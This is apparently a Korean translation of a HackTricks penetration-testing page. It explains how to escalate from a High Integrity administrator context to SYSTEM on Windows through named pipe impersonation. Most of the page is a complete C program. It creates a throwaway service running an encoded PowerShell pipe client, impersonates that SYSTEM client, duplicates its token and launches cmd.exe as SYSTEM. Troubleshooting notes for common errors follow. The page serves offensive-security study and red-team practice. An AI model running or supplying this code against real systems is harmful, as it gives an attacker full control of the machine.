# <span class="translation-source-anchor" id="from-high-integrity-to-system-with-name-pipes"></span>네임드 파이프로 High Integrity에서 SYSTEM으로

{{#include ../../banners/hacktricks-training.md}}

네임드 파이프 가장의 **관리자/SCM 변형**입니다. 권한이 상승된 프로세스가 임시 서비스를 만들고, 그 서비스의 자식 프로세스가 `SYSTEM`으로 연결되면 해당 클라이언트를 가장합니다. 시작 컨텍스트에서 서비스를 만들 수 없지만 `SeImpersonatePrivilege`가 있다면 권한 있는 서비스 유도 방식을 사용하세요. 자세한 내용은 [네임드 파이프 클라이언트 가장](named-pipe-client-impersonation.md) 및 [RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato](roguepotato-and-printspoofer.md)를 참조하세요. 서비스를 만들려면 SCM에 대한 액세스 권한과 새 서비스에 대한 `SERVICE_START` 액세스 권한이 필요하며, `CreateProcessWithTokenW`에는 `SeImpersonatePrivilege`가 필요합니다.<sup>[[2]](#references)[[3]](#references)</sup>

예상되는 시작 컨텍스트를 빠르게 확인합니다:

```cmd
whoami /groups | findstr /i "High Mandatory"
whoami /priv | findstr /i "SeImpersonatePrivilege"
sc.exe query PiperSrv
```

**코드 흐름:**

1. 서비스를 시작하기 **전에** 네임드 파이프 서버를 만듭니다. 대기 중 `ConnectNamedPipe`가 `FALSE`를 반환하고 오류가 `ERROR_PIPE_CONNECTED`라면 성공으로 처리합니다. 이는 `CreateNamedPipe`와 `ConnectNamedPipe` 사이에 클라이언트가 먼저 연결을 완료했다는 뜻입니다.<sup>[[4]](#references)</sup>
2. 만든 파이프에 연결해 데이터를 쓰는 서비스를 만들고 시작합니다. 서비스 코드는 다음 인코딩된 PS 코드를 실행합니다: `$pipe = new-object System.IO.Pipes.NamedPipeClientStream("piper"); $pipe.Connect(); $sw = new-object System.IO.StreamWriter($pipe); $sw.WriteLine("Go"); $sw.Dispose();`
3. 서비스가 연결되어 데이터를 쓴 후 `ImpersonateNamedPipeClient`를 호출하고, 생성된 스레드 토큰을 연 다음 기본 토큰으로 복제합니다.<sup>[[1]](#references)</sup>
4. 이 기본 토큰을 사용해 `cmd.exe`를 실행합니다.<sup>[[2]](#references)</sup>

이 방법을 사용하려면 호출자에게 서비스를 만들고 시작할 권한과 `CreateProcessWithTokenW`에 필요한 권한(일반적으로 `SeImpersonatePrivilege`)이 있어야 합니다. 이는 High Integrity에서 SYSTEM으로 권한을 높이는 기법이지, 임의의 낮은 권한 사용자에게 제공되는 기본 기능이 아닙니다.<sup>[[2]](#references)[[3]](#references)</sup>

> [!WARNING]
> 서비스 생성 또는 시작에 실패해도 이 예제는 파이프 스레드에 신호를 보내지 않아 무기한 대기할 수 있습니다. 실험실 환경 외부에서 사용하기 전에 오류 처리를 추가하고 중첩 파이프에 시간 제한을 설정하세요. 또한 충돌을 방지하기 위해 임의의 파이프/서비스 이름을 사용하세요.

`ImpersonateNamedPipeClient`는 **마지막으로 읽은 메시지**와 연결된 컨텍스트를 채택하므로, 연결만으로는 충분하지 않습니다. 권한 있는 클라이언트가 데이터를 쓰게 하고 `ReadFile`이 데이터를 반환했는지 확인한 뒤 가장하세요. 스레드 가장 토큰을 `SecurityImpersonation` 수준의 `TokenPrimary` 토큰으로 복제하세요. 프로세스 생성 API가 사용하는 것은 기본 토큰입니다.<sup>[[1]](#references)[[5]](#references)</sup>

```c
#include <windows.h>
#include <time.h>

#pragma comment (lib, "advapi32")
#pragma comment (lib, "kernel32")

#define PIPESRV "PiperSrv"
#define MESSAGE_SIZE 512

DWORD WINAPI ServiceGo(LPVOID lpParam) {

	SC_HANDLE scManager;
	SC_HANDLE scService;

	scManager = OpenSCManager(NULL, SERVICES_ACTIVE_DATABASE, SC_MANAGER_ALL_ACCESS);

	if (scManager == NULL) {
		return FALSE;
	}

	// create Piper service
	scService = CreateServiceA(scManager, PIPESRV, PIPESRV, SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
		SERVICE_DEMAND_START, SERVICE_ERROR_NORMAL,
		"C:\\Windows\\System32\\cmd.exe /c powershell.exe -EncodedCommand JABwAGkAcABlACAAPQAgAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABTAHkAcwB0AGUAbQAuAEkATwAuAFAAaQBwAGUAcwAuAE4AYQBtAGUAZABQAGkAcABlAEMAbABpAGUAbgB0AFMAdAByAGUAYQBtACgAIgBwAGkAcABlAHIAIgApADsAIAAkAHAAaQBwAGUALgBDAG8AbgBuAGUAYwB0ACgAKQA7ACAAJABzAHcAIAA9ACAAbgBlAHcALQBvAGIAagBlAGMAdAAgAFMAeQBzAHQAZQBtAC4ASQBPAC4AUwB0AHIAZQBhAG0AVwByAGkAdABlAHIAKAAkAHAAaQBwAGUAKQA7ACAAJABzAHcALgBXAHIAaQB0AGUATABpAG4AZQAoACIARwBvACIAKQA7ACAAJABzAHcALgBEAGkAcwBwAG8AcwBlACgAKQA7AA==",
		NULL, NULL, NULL, NULL, NULL);

	if (scService == NULL) {
		//printf("[!] CreateServiceA() failed: [%d]\n", GetLastError());
		return FALSE;
	}

	// launch it
	StartService(scService, 0, NULL);

	// wait a bit and then cleanup
	Sleep(10000);
	DeleteService(scService);

	CloseServiceHandle(scService);
	CloseServiceHandle(scManager);
}

int main() {

	LPCSTR sPipeName = "\\\\.\\pipe\\piper";
	HANDLE hSrvPipe;
	HANDLE th;
	BOOL bPipeConn;
	char pPipeBuf[MESSAGE_SIZE];
	DWORD dBRead = 0;

	HANDLE hImpToken;
	HANDLE hNewToken;
	STARTUPINFOW si;
	PROCESS_INFORMATION pi;

	// open pipe
	hSrvPipe = CreateNamedPipeA(sPipeName, PIPE_ACCESS_DUPLEX, PIPE_TYPE_MESSAGE | PIPE_WAIT,
		PIPE_UNLIMITED_INSTANCES, 1024, 1024, 0, NULL);

	// create and run service
	th = CreateThread(0, 0, ServiceGo, NULL, 0, 0);

	// wait for the connection from the service
	bPipeConn = ConnectNamedPipe(hSrvPipe, NULL);
	if (!bPipeConn && GetLastError() == ERROR_PIPE_CONNECTED) {
		bPipeConn = TRUE; // Client connected between CreateNamedPipe and ConnectNamedPipe
	}
	if (bPipeConn) {
		if (!ReadFile(hSrvPipe, &pPipeBuf, MESSAGE_SIZE, &dBRead, NULL) || dBRead == 0) {
			return -6;
		}

		// impersonate the service (SYSTEM)
		if (ImpersonateNamedPipeClient(hSrvPipe) == 0) {
			return -1;
		}

		// wait for the service to cleanup
		WaitForSingleObject(th, INFINITE);

		// get a handle to impersonated token
		if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &hImpToken)) {
			return -2;
		}

		// create new primary token for new process
		if (!DuplicateTokenEx(hImpToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation,
			TokenPrimary, &hNewToken)) {
			return -4;
		}

		//Sleep(20000);
		// spawn cmd.exe as full SYSTEM user
		ZeroMemory(&si, sizeof(si));
		si.cb = sizeof(si);
		ZeroMemory(&pi, sizeof(pi));
		if (!CreateProcessWithTokenW(hNewToken, 0, L"C:\\Windows\\System32\\cmd.exe", NULL,
			CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
			return -5;
		}

		// revert back to original security context
		RevertToSelf();

	}

	return 0;
}
```

### <span class="translation-source-anchor" id="failure-triage"></span>오류 진단

- `ConnectNamedPipe == FALSE`이고 `ERROR_PIPE_CONNECTED`인 경우: 계속 진행하세요. 파이프는 이미 연결되어 있습니다.<sup>[[4]](#references)</sup>
- `ImpersonateNamedPipeClient`가 `ERROR_CANNOT_IMPERSONATE`(`1368`) 오류로 실패하는 경우: SYSTEM 클라이언트가 실제로 데이터를 썼고 `ReadFile`이 완료되었는지 확인하세요. 클라이언트가 요청한 가장 수준도 확인하세요. 식별/익명 수준의 클라이언트는 완전히 가장할 수 없습니다.<sup>[[1]](#references)</sup>
- `CreateProcessWithTokenW`가 `ERROR_PRIVILEGE_NOT_HELD`(`1314`) 오류로 실패하는 경우: 원래 호출자에게 `SeImpersonatePrivilege`가 없습니다. High Integrity 관리자 컨텍스트에서는 [High에서 System으로 SeImpersonate](seimpersonate-from-high-to-system.md)에 설명된 토큰 복사 방식을 사용하거나, 필요한 권한이 있다면 SYSTEM을 가장하는 동안 `CreateProcessAsUserW`를 사용하세요.<sup>[[2]](#references)</sup>
- `CreateServiceA`가 `ERROR_SERVICE_EXISTS`(`1073`)를 반환하는 경우: 남아 있는 `PiperSrv` 항목을 삭제하거나 `PIPESRV`를 무작위 이름으로 바꾸세요. 트리거 실행 후에는 항상 임시 서비스를 삭제하세요.<sup>[[3]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft Learn — `ImpersonateNamedPipeClient`](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [Microsoft Learn — `CreateProcessWithTokenW`](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [3] [Microsoft Learn — `CreateServiceA`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)
- [4] [Microsoft Learn — `ConnectNamedPipe`](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-connectnamedpipe)
- [5] [Microsoft Learn — `DuplicateTokenEx`](https://learn.microsoft.com/en-us/windows/win32/api/securitybaseapi/nf-securitybaseapi-duplicatetokenex)
{{#include ../../banners/hacktricks-training.md}}
